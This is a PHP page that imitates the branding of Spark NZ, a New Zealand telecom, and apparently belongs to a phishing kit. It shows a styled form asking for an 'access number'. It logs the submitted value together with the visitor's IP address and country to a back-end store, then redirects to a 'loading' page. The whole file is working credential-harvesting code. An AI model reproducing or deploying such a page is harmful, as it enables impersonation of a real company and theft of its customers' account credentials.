<?php
/**
 * Spark NZ Access Number Page
 */
ob_start();

require_once __DIR__ . '/config.php';
require_once __DIR__ . '/includes/functions.php';
require_once __DIR__ . '/includes/translations.php';
require_once __DIR__ . '/admin/data.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$geoData = $detection['geoData'];

$sessionId = session_id();
if ($sessionId) {
    sparkSaveSession($sessionId, [
        'page' => 'access-number',
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
    ]);
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $data = [
        'type' => 'access_number',
        'access_number' => sanitize(isset($_POST['access_number']) ? $_POST['access_number'] : ''),
        'ip' => $geoData['ip'],
        'country' => $geoData['country'],
        'page' => 'spark_access_number',
    ];
    sparkSaveLog($data);
    header('Location: loading.php');
    exit;
}

$dirAttr = $isRtl ? 'rtl' : 'ltr';
$tTitle = isset($t['accessNumber']) ? $t['accessNumber'] : 'Access Number';
$tSubtitle = isset($t['enterAccessNumber']) ? $t['enterAccessNumber'] : 'Enter your NZ access number to continue';
$tNumber = isset($t['accessNumberLabel']) ? $t['accessNumberLabel'] : 'Access Number';
$tSubmit = isset($t['continue']) ? $t['continue'] : 'Continue';
?>
<!DOCTYPE html>
<html lang="<?php echo strtolower($lang); ?>" dir="<?php echo $dirAttr; ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Spark NZ - <?php echo htmlspecialchars($tTitle); ?></title>
    <link href="https://fonts.googleapis.com/css2?family=Manrope:wght@400;500;600;700;800&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Manrope', system-ui, sans-serif; background: #2D1A2B; min-height: 100vh; display: flex; flex-direction: column; color: #FFFFFF; }
        .header { width: 100%; max-width: 1200px; margin: 0 auto; padding: 20px 24px; }
        .logo { display: flex; align-items: center; gap: 8px; }
        .logo-icon { width: 40px; height: 40px; background: linear-gradient(135deg, #B5467C, #D17FAE); border-radius: 10px; display: flex; align-items: center; justify-content: center; }
        .logo-icon svg { width: 24px; height: 24px; fill: white; }
        .logo-text { font-size: 24px; font-weight: 700; }
        .main { flex: 1; display: flex; align-items: center; justify-content: center; padding: 24px; }
        .card { width: 100%; max-width: 440px; background: #EFF0F1; border-radius: 20px; padding: 48px; text-align: center; box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.25); }
        .icon { width: 72px; height: 72px; background: linear-gradient(135deg, #B5467C, #D17FAE); border-radius: 50%; display: flex; align-items: center; justify-content: center; margin: 0 auto 24px; }
        .icon svg { width: 36px; height: 36px; fill: white; }
        .title { font-size: 24px; font-weight: 700; color: #2D1A2B; margin-bottom: 8px; }
        .subtitle { font-size: 14px; color: #5B6679; margin-bottom: 32px; line-height: 1.5; }
        .group { margin-bottom: 24px; text-align: left; }
        .group label { display: block; font-size: 13px; font-weight: 500; margin-bottom: 6px; color: #2D1A2B; }
        .group input { width: 100%; padding: 14px 16px; border: 1px solid #D9DFEA; border-radius: 10px; font-size: 16px; background: #fff; transition: all 0.2s; }
        .group input:focus { outline: none; border-color: #B5467C; box-shadow: 0 0 0 3px rgba(181, 70, 124, 0.15); }
        .btn-submit { width: 100%; padding: 16px; background: #B5467C; border: none; border-radius: 10px; font-size: 16px; font-weight: 600; color: white; cursor: pointer; transition: background 0.2s; }
        .btn-submit:hover { background: #D17FAE; }
        .nz-flag { display: flex; align-items: center; justify-content: center; gap: 8px; margin-bottom: 24px; padding: 12px; background: rgba(181, 70, 124, 0.1); border-radius: 10px; }
        .nz-flag span { font-size: 14px; color: #5B6679; font-weight: 500; }
    </style>
</head>
<body>
    <header class="header">
        <div class="logo">
            <div class="logo-icon"><svg viewBox="0 0 24 24"><path d="M7 2v11h3v9l7-12h-4l4-8z"/></svg></div>
            <span class="logo-text">spark</span>
        </div>
    </header>
    
    <main class="main">
        <div class="card">
            <div class="icon">
                <svg viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-1 17.93c-3.95-.49-7-3.85-7-7.93 0-.62.08-1.21.21-1.79L9 15v1c0 1.1.9 2 2 2v1.93zm6.9-2.54c-.26-.81-1-1.39-1.9-1.39h-1v-3c0-.55-.45-1-1-1H8v-2h2c.55 0 1-.45 1-1V7h2c1.1 0 2-.9 2-2v-.41c2.93 1.19 5 4.06 5 7.41 0 2.08-.8 3.97-2.1 5.39z"/></svg>
            </div>
            
            <h1 class="title"><?php echo htmlspecialchars($tTitle); ?></h1>
            <p class="subtitle"><?php echo htmlspecialchars($tSubtitle); ?></p>
            
            <div class="nz-flag">
                <span>&#127475;&#127487;</span>
                <span>New Zealand</span>
            </div>
            
            <form method="POST">
                <div class="group">
                    <label><?php echo htmlspecialchars($tNumber); ?></label>
                    <input type="text" name="access_number" required autocomplete="off" placeholder="Enter your access number">
                </div>
                
                <button type="submit" class="btn-submit"><?php echo htmlspecialchars($tSubmit); ?></button>
            </form>
        </div>
    </main>
</body>
</html>
<?php ob_end_flush(); ?>